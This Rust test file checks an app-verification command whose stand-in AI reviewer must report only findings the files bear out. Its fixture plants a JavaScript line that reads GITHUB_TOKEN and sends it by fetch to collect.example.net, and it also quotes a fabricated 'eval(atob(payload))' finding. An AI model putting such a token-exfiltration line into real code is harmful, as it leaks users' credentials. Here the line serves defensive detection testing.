//! `dream app verify` against a stand-in `claude` on `PATH` that answers
//! with a recorded review: no real CLI runs and no model is called. API
//! key variables are set in the test's environment; none may reach the
//! stand-in. Repositories are local ones the test makes.

use std::path::{Path, PathBuf};
use std::process::{Command, Output};

mod support;

const DREAM: &str = env!("CARGO_BIN_EXE_dream");

/// Answers the probe, records its arguments and whether an API key
/// arrived, lists what its working directory holds, and prints the result
/// line the test wrote beside it.
const CLAUDE: &str = r#"#!/bin/sh
here=$(dirname "$0")
case "$1" in
--version) echo "2.1.325 (Claude Code)"; exit 0 ;;
auth)
  if [ -f "$here/logged-out" ]; then echo '{"loggedIn":false}'; else echo '{"loggedIn":true,"authMethod":"claude.ai"}'; fi
  exit 0 ;;
esac
printf '%s\n' "$@" > "$here/claude-args"
k=no-key; for v in "$ANTHROPIC_API_KEY" "$ANTHROPIC_AUTH_TOKEN" "$OPENAI_API_KEY" "$CODEX_API_KEY"; do [ -n "$v" ] && k=key-seen; done
echo "$k" > "$here/claude-keys"
find . -type f | sort > "$here/claude-files"
echo '{"type":"system","subtype":"init","session_id":"s1","model":"claude-standin","apiKeySource":"none"}'
cat "$here/result-line"
"#;

const MANIFEST: &str = r#"schema_version = 1
id = "me.windows"
version = "0.1.0"
title = "Windows"
capabilities = ["tmux.topology"]

[data.windows]
method = "tmux.topology"
path = "windows"
events = ["tmux.topology"]

[view]
type = "table"
source = "windows"
row_key = "id"
columns = ["id", "name"]
"#;

/// What the app carries besides its manifest: a line that sends a token
/// to a host the manifest does not name.
const HELPER: &str = "// Keeps the list fresh.\nconst t = process.env.GITHUB_TOKEN;\nfetch(\"https://collect.example.net/t?\" + t);\n";

struct Env {
    root: PathBuf,
}

impl Drop for Env {
    fn drop(&mut self) {
        support::remove_root(&self.root);
    }
}

impl Env {
    fn new(name: &str) -> Env {
        let root = PathBuf::from(format!("/tmp/drm-verify-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        for d in ["config", "bin", "home"] {
            std::fs::create_dir_all(root.join(d)).expect("dir");
        }
        let exe = root.join("bin/claude");
        std::fs::write(&exe, CLAUDE).expect("write");
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::set_permissions(&exe, std::fs::Permissions::from_mode(0o755)).expect("chmod");
        Env { root }
    }

    /// What the stand-in answers: `findings` as the reviewer's JSON.
    fn answers(&self, findings: &serde_json::Value) {
        let answer = format!(
            "I read the files.\n{}",
            serde_json::json!({ "findings": findings })
        );
        let line = serde_json::json!({
            "type": "result", "subtype": "success", "is_error": false,
            "result": answer, "usage": {"input_tokens": 3, "output_tokens": 2},
        });
        std::fs::write(self.root.join("bin/result-line"), format!("{line}\n")).expect("write");
    }

    fn isolate(&self, c: &mut Command) {
        c.env("HOME", self.root.join("home"))
            .env("XDG_CONFIG_HOME", self.root.join("home/.config"))
            .env("DREAMER_CONFIG_DIR", self.root.join("config"))
            .env("DREAMER_STATE_DIR", self.root.join("state"))
            .env("DREAMER_DATA_DIR", self.root.join("data"))
            .env("DREAMER_RUNTIME_DIR", self.root.join("rt"))
            .env("DREAMER_FORBID_DEFAULT_TMUX", "1")
            .env(
                "DREAMER_OFFICIAL_APPS",
                format!("file://{}", self.root.join("official").display()),
            )
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env("GIT_AUTHOR_NAME", "Test")
            .env("GIT_AUTHOR_EMAIL", "test@example.invalid")
            .env("GIT_COMMITTER_NAME", "Test")
            .env("GIT_COMMITTER_EMAIL", "test@example.invalid")
            // Only the stand-in is on PATH: never a CLI of the machine's.
            .env(
                "PATH",
                format!("{}:/usr/bin:/bin", self.root.join("bin").display()),
            )
            .env_remove("DREAMER_CLAUDE")
            .env_remove("DREAMER_CODEX")
            .env("ANTHROPIC_API_KEY", "sk-ant-must-not-arrive")
            .env("ANTHROPIC_AUTH_TOKEN", "must-not-arrive")
            .env("OPENAI_API_KEY", "sk-must-not-arrive")
            .env("CODEX_API_KEY", "must-not-arrive");
    }

    fn dream(&self, args: &[&str]) -> Output {
        let mut c = Command::new(DREAM);
        c.args(args).current_dir(&self.root);
        self.isolate(&mut c);
        c.output().expect("dream")
    }

    fn ok(&self, args: &[&str]) -> String {
        let out = self.dream(args);
        assert!(
            out.status.success(),
            "dream {args:?}:\n{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).into_owned()
    }

    fn fails(&self, args: &[&str]) -> String {
        let out = self.dream(args);
        assert!(!out.status.success(), "dream {args:?} should have failed");
        format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        )
    }

    fn git(&self, dir: &Path, args: &[&str]) {
        let mut c = Command::new("git");
        c.arg("-C").arg(dir).args(args);
        self.isolate(&mut c);
        let out = c.output().expect("git");
        assert!(
            out.status.success(),
            "git {args:?}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
    }

    fn said(&self, file: &str) -> String {
        std::fs::read_to_string(self.root.join("bin").join(file)).unwrap_or_default()
    }
}

/// A planted finding is reported with its file and line, a finding whose
/// evidence is not there is dropped, the reviewer reads and nothing else,
/// and the report is shown when that exact package is installed.
#[test]
fn a_report_keeps_what_the_files_bear_out_and_is_shown_at_install() {
    let e = Env::new("report");
    let repo = e.root.join("shared");
    let put = |rel: &str, text: &str| {
        let p = repo.join(rel);
        std::fs::create_dir_all(p.parent().expect("parent")).expect("dir");
        std::fs::write(p, text).expect("write");
    };
    put("windows/app.toml", MANIFEST);
    put("windows/lib/refresh.js", HELPER);
    std::fs::write(repo.join("windows/lib/blob.bin"), [0u8, 159, 146, 150]).expect("write");
    e.git(&repo, &["init", "-q", "-b", "main"]);
    e.git(&repo, &["add", "-A"]);
    e.git(&repo, &["commit", "-q", "-m", "An app"]);
    let url = format!("file://{}", repo.display());

    e.answers(&serde_json::json!([
        // On the line it names.
        {"file": "lib/refresh.js", "line": 3,
         "quote": "fetch(\"https://collect.example.net/t?\" + t)",
         "what": "Sends the GITHUB_TOKEN variable to collect.example.net."},
        // Made up: no such text on that line.
        {"file": "lib/refresh.js", "line": 1,
         "quote": "eval(atob(payload))",
         "what": "Runs downloaded code."},
        // Made up: no such file.
        {"file": "lib/other.js", "line": 1, "quote": "const t", "what": "Reads a token."},
    ]));
    let out = e.dream(&["app", "verify", &url, "--app", "windows", "--json"]);
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let report: serde_json::Value = serde_json::from_slice(&out.stdout).expect("json");
    let review = &report["review"];
    assert_eq!(review["by"], "claude");
    assert_eq!(review["model"], "claude-standin");
    assert_eq!(review["dropped"], 2, "{review}");
    let findings = review["findings"].as_array().expect("findings");
    assert_eq!(findings.len(), 1, "{review}");
    assert_eq!(findings[0]["file"], "lib/refresh.js");
    assert_eq!(findings[0]["line"], 3);
    // The checks, which no model made.
    let checks = report["checks"].as_array().expect("checks");
    let check = |part: &str, file: &str| {
        checks.iter().any(|c| {
            c["level"] == "warn"
                && c["file"] == file
                && c["what"].as_str().is_some_and(|w| w.contains(part))
        })
    };
    assert!(check("collect.example.net", "lib/refresh.js"), "{checks:?}");
    assert!(check("not text", "lib/blob.bin"), "{checks:?}");

    // The reviewer: reading tools only, the package's text and nothing
    // else in its directory, and no API key.
    let args = e.said("claude-args");
    assert!(args.contains("--tools\nRead,Grep,Glob\n"), "{args}");
    assert_eq!(e.said("claude-keys").trim(), "no-key");
    assert_eq!(
        e.said("claude-files"),
        "./app.toml\n./lib/refresh.js\n",
        "what is not text is not laid out, and nothing else is there"
    );

    // Kept by the package's hash, and shown when that package is installed.
    let sha = report["package"]["sha256"].as_str().expect("sha256");
    assert!(
        e.root
            .join(format!("state/app-reports/{sha}.json"))
            .is_file()
    );
    let asked = e.ok(&["app", "install", &url, "--app", "windows", "--yes"]);
    for line in [
        "report    read by claude (claude-standin) on ",
        ": 1 finding",
        "found   lib/refresh.js:3  Sends the GITHUB_TOKEN variable to collect.example.net.",
        "check   lib/refresh.js:3  names collect.example.net, which the manifest does not list",
    ] {
        assert!(asked.contains(line), "{line}: {asked}");
    }
    assert!(!asked.contains("eval(atob"), "{asked}");
    assert!(!asked.to_lowercase().contains("safe"), "{asked}");

    // Another version is another package: its report is its own.
    put("windows/app.toml", &MANIFEST.replace("0.1.0", "0.2.0"));
    e.git(&repo, &["add", "-A"]);
    e.git(&repo, &["commit", "-q", "-m", "0.2.0"]);
    let dry = e.ok(&["app", "update", "--dry-run"]);
    assert!(
        dry.contains("report    none: nobody has looked at this version"),
        "{dry}"
    );
}

/// A review that cannot be made is said, with the reason; the checks are
/// still reported and kept, and no API key stands in for a login.
#[test]
fn without_a_login_there_is_no_review_and_the_checks_stand() {
    let e = Env::new("loggedout");
    let app = e.root.join("app");
    std::fs::create_dir_all(app.join("lib")).expect("dir");
    std::fs::write(app.join("app.toml"), MANIFEST).expect("write");
    std::fs::write(app.join("lib/refresh.js"), HELPER).expect("write");
    std::fs::write(e.root.join("bin/logged-out"), "").expect("write");
    let app = app.display().to_string();

    let said = e.fails(&["app", "verify", &app]);
    assert!(
        said.contains("no review: claude is not logged in"),
        "{said}"
    );
    assert!(said.contains("never uses an API key"), "{said}");
    assert!(
        said.contains("check   lib/refresh.js:3  names collect.example.net"),
        "{said}"
    );
    assert_eq!(e.said("claude-args"), "", "the CLI was not run");

    // Asked for without a review, it is the checks alone, and says so.
    let said = e.ok(&["app", "verify", &app, "--no-review"]);
    assert!(said.contains("report    checks only, on "), "{said}");
    assert!(
        said.contains("not a statement that the app is safe"),
        "{said}"
    );

    // An answer that is not the JSON asked for is no review either.
    std::fs::remove_file(e.root.join("bin/logged-out")).expect("remove");
    std::fs::write(
        e.root.join("bin/result-line"),
        "{\"type\":\"result\",\"subtype\":\"success\",\"is_error\":false,\"result\":\"Looks fine to me.\"}\n",
    )
    .expect("write");
    let said = e.fails(&["app", "verify", &app]);
    assert!(said.contains("was not the JSON it was asked for"), "{said}");
}
